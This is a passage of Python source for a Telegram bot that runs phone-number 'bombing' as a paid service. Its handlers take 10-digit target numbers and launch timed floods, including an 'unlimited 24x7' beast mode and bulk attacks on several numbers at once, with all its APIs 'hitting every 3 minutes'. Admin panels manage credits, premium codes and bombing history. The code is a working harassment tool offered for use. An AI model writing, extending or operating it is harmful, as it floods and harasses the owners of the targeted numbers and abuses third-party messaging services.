                InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{text}"),
                InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{text}")
            )
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
            
            msg = bot.send_message(chat_id, processing_text, parse_mode='Markdown', reply_markup=keyboard)
            
            bot.reply_to(message, f"🚀 *Started on {text}*\n⏱️ 5 minutes\n📊 Processing started...", parse_mode='Markdown')
            
            start_single_bombing(chat_id, text, user_id, 5, bot, msg.message_id, False)
            del pending_actions[user_id]
            return
        
        # ====== BEAST BOMB ======
        if action == "beast_bomb":
            if len(text) != 10 or not text.isdigit():
                bot.reply_to(message, "❌ *Invalid! Enter 10 digits.*", parse_mode='Markdown')
                return
            
            processing_text = f"""🔥 *BEAST MODE ACTIVATED*

📱 Target: `{text}`
⏱️ Time: `0m 0s`
✅ Success: `0`
❌ Failed: `0`
📊 Progress: `0%`
`░░░░░░░░░░░░░░░░░░░░`

Status: *UNLIMITED 24x7*"""
            
            keyboard = InlineKeyboardMarkup()
            keyboard.add(
                InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{text}"),
                InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{text}")
            )
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
            
            msg = bot.send_message(chat_id, processing_text, parse_mode='Markdown', reply_markup=keyboard)
            
            beast_mode_users[user_id] = {"active": True, "start_time": time.time()}
            bot.reply_to(message, f"🔥 *BEAST MODE ACTIVATED!*\n📱 {text}\n⏱️ 24x7 Unlimited\n📊 Processing started...", parse_mode='Markdown')
            
            start_single_bombing(chat_id, text, user_id, 1440, bot, msg.message_id, True)
            del pending_actions[user_id]
            return
        
        # ====== PREMIUM BOMB ======
        if action == "premium_bomb":
            numbers = [num.strip() for num in text.split(",") if num.strip().isdigit() and len(num.strip()) == 10]
            
            if not numbers:
                bot.reply_to(message, "❌ *Invalid numbers!*", parse_mode='Markdown')
                return
            
            total_slots = pending_actions[user_id].get("total_slots", 5)
            available_slots = pending_actions[user_id].get("slots", total_slots)
            duration = pending_actions[user_id].get("duration", 5)
            
            numbers = numbers[:available_slots]
            
            if not numbers:
                bot.reply_to(message, "❌ *No slots available!*", parse_mode='Markdown')
                del pending_actions[user_id]
                return
            
            text_msg = f"""✅ *{len(numbers)} number(s) queued for Bulk MIX:*

{chr(10).join([f'{i+1}. `{num}`' for i, num in enumerate(numbers)])}

⏱️ *Enter duration in minutes (1-{duration * 60}):*"""
            
            bot.reply_to(message, text_msg, parse_mode='Markdown')
            pending_actions[user_id] = {"action": "premium_duration", "numbers": numbers, "duration": duration}
            return
        
        # ====== PREMIUM DURATION ======
        if action == "premium_duration":
            try:
                duration = int(text)
                max_duration = pending_actions[user_id].get("duration", 5) * 60
                
                if duration < 1 or duration > max_duration:
                    bot.reply_to(message, f"❌ *Between 1 and {max_duration} minutes!*", parse_mode='Markdown')
                    return
                
                numbers = pending_actions[user_id]["numbers"]
                
                for num in numbers:
                    processing_text = f"""🔄 *PROCESSING BOMB*

📱 Target: `{num}`
⏱️ Time: `0m 0s`
✅ Success: `0`
❌ Failed: `0`
📊 Progress: `0%`
`░░░░░░░░░░░░░░░░░░░░`

Status: *STARTING...*"""
                    
                    keyboard = InlineKeyboardMarkup()
                    keyboard.add(
                        InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{num}"),
                        InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{num}")
                    )
                    keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                    
                    msg = bot.send_message(chat_id, processing_text, parse_mode='Markdown', reply_markup=keyboard)
                    start_single_bombing(chat_id, num, user_id, duration, bot, msg.message_id, True)
                
                bot.reply_to(message, f"🚀 *Started on {len(numbers)} numbers!*\n⏱️ {duration} minutes\n⚡ All {len(ALL_APIS)} APIs hitting every 3 minutes!\n📊 Click Stats to view all", parse_mode='Markdown')
                del pending_actions[user_id]
            except:
                bot.reply_to(message, "❌ *Enter valid number!*", parse_mode='Markdown')
            return
        
        # ====== ADMIN ACTIONS ======
        if action == "admin_get_user":
            try:
                target_id = int(text)
                user = db.get_user(target_id)
                if user:
                    bomb_count = len(BOMBED_NUMBERS.get(target_id, []))
                    text_msg = f"""👤 *USER INFO*

ID: `{target_id}`
Username: @{user[1] or 'No username'}
Plan: `{user[3]}`
Credits: `{user[2]}`
Status: `{user[4]}`
Verified: `{'✅' if user[5] else '❌'}`
Joined: `{user[6]}`
Numbers Bombed: `{bomb_count}`
Referrals: `{user[9]}`
Beast: `{'✅' if user[11] else '❌'}`
Premium Expiry: `{user[7] or 'N/A'}`"""
                    bot.reply_to(message, text_msg, parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_get_history":
            try:
                target_id = int(text)
                history = db.get_bombing_history(target_id, 10)
                if history:
                    text_msg = f"📊 *HISTORY for* `{target_id}`\n\n"
                    for i, h in enumerate(history, 1):
                        status_emoji = "✅" if h[5] == "completed" else "🛑"
                        text_msg += f"""{i}. 📱 `{h[0]}`
   📅 {h[1]}
   ⏱️ {h[2]}
   ✅ {h[3]} ❌ {h[4]}
   Progress: `{h[6]}%`
   Status: {status_emoji}
   
"""
                    bot.reply_to(message, text_msg, parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *No history!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_set_days":
            try:
                days = int(text)
                if days < 1 or days > 365:
                    bot.reply_to(message, "❌ *Days must be 1-365!*", parse_mode='Markdown')
                    return
                
                plan_type = pending_actions[user_id]["plan_type"]
                code = db.generate_premium_code(plan_type, days)
                
                plan_names = {"standard": "STANDARD", "premium": "PREMIUM", "ultimate": "ULTIMATE", "beast": "BEAST PRO"}
                bot.reply_to(message, f"✅ *Code Generated!*\n\n`{code}`\nPlan: {plan_names[plan_type]}\nDays: {days}\nUse: /redeem {code}", parse_mode='Markdown')
                del pending_actions[user_id]
                show_admin_panel(chat_id, bot)
            except:
                bot.reply_to(message, "❌ *Enter valid number!*", parse_mode='Markdown')
            return
        
        if action == "admin_give_credits":
            try:
                parts = text.split()
                if len(parts) != 2:
                    bot.reply_to(message, "❌ *Format: user_id credits*", parse_mode='Markdown')
                    return
                target_id = int(parts[0])
                amount = int(parts[1])
                user = db.get_user(target_id)
                if user:
                    db.update_user(target_id, 'credits', user[2] + amount)
                    bot.reply_to(message, f"✅ *Added {amount} credits to* `{target_id}`\nNew balance: `{user[2] + amount}`", parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid input!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_remove_credits":
            try:
                parts = text.split()
                if len(parts) != 2:
                    bot.reply_to(message, "❌ *Format: user_id credits*", parse_mode='Markdown')
                    return
                target_id = int(parts[0])
                amount = int(parts[1])
                user = db.get_user(target_id)
                if user:
                    new_balance = max(0, user[2] - amount)
                    db.update_user(target_id, 'credits', new_balance)
                    bot.reply_to(message, f"✅ *Removed {amount} credits from* `{target_id}`\nNew balance: `{new_balance}`", parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid input!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_reset":
            try:
                target_id = int(text)
                user = db.get_user(target_id)
                if user:
                    db.update_user(target_id, 'credits', 0)
                    bot.reply_to(message, f"✅ *Credits reset for* `{target_id}`", parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_beast_toggle":
            try:
                target_id = int(text)
                user = db.get_user(target_id)
                if user:
                    if target_id in beast_mode_users and beast_mode_users[target_id].get("active", False):
                        beast_mode_users[target_id]["active"] = False
                        bot.reply_to(message, f"🔥 *Beast Mode OFF for* `{target_id}`", parse_mode='Markdown')
                    else:
                        beast_mode_users[target_id] = {"active": True, "start_time": time.time()}
                        db.update_user(target_id, 'beast_mode', 1)
                        bot.reply_to(message, f"🔥 *Beast Mode ON for* `{target_id}`", parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_verify":
            try:
                target_id = int(text)
                user = db.get_user(target_id)
                if user:
                    db.update_user(target_id, 'verified', 1)
                    bot.reply_to(message, f"✅ *User* `{target_id}` *verified!*", parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *User not found!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "admin_view_history":
            try:
                target_id = int(text)
                history = db.get_bombing_history(target_id, 50)
                if history:
                    text_msg = f"📊 *ALL HISTORY for* `{target_id}`\n\n"
                    for i, h in enumerate(history, 1):
                        status_emoji = "✅" if h[5] == "completed" else "🛑"
                        text_msg += f"""{i}. 📱 `{h[0]}`
   📅 {h[1]}
   ⏱️ {h[2]}
   ✅ {h[3]} ❌ {h[4]}
   Progress: `{h[6]}%`
   Status: {status_emoji}
   
"""
                    bot.reply_to(message, text_msg, parse_mode='Markdown')
                else:
                    bot.reply_to(message, "❌ *No history!*", parse_mode='Markdown')
            except:
                bot.reply_to(message, "❌ *Invalid ID!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        if action == "confirm_clear":
            if text.lower() in ["yes", "y"]:
                db.delete_bombing_history(user_id)
                bot.reply_to(message, "✅ *All history cleared!*", parse_mode='Markdown')
            else:
                bot.reply_to(message, "❌ *Cancelled!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            show_main_menu(chat_id, bot)
            return
    
    return bot

# ====== MAIN ======
def main():
    # Start web server
    web_thread = threading.Thread(target=run_web_server, daemon=True)
    web_thread.start()
    print("🌐 Web server started on port 8080")
    
    # Periodic GitHub backup every 30 minutes
    def periodic_backup():
        while True:
            time.sleep(1800)
            backup_to_github()
            print(f"📤 GitHub backup at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    
    backup_thread = threading.Thread(target=periodic_backup, daemon=True)
    backup_thread.start()
    
    # Setup and run bot
    bot = setup_bot()
    
    print("🤖 Bot is running...")
    print(f"📱 Username: @{BOT_USERNAME}")
    print(f"👑 Admins: {ADMIN_IDS}")
    print(f"📢 Force Join Channels: {len(FORCE_JOIN_CHANNELS)}")
    print(f"📡 Total APIs: {len(ALL_APIS)}")
    print(f"🔧 Maintenance Mode: {'ON' if is_maintenance() else 'OFF'}")
    print("💾 Database: SQLite (backup to GitHub every 30 min)")
    
    bot.infinity_polling()

if __name__ == "__main__":
    main()
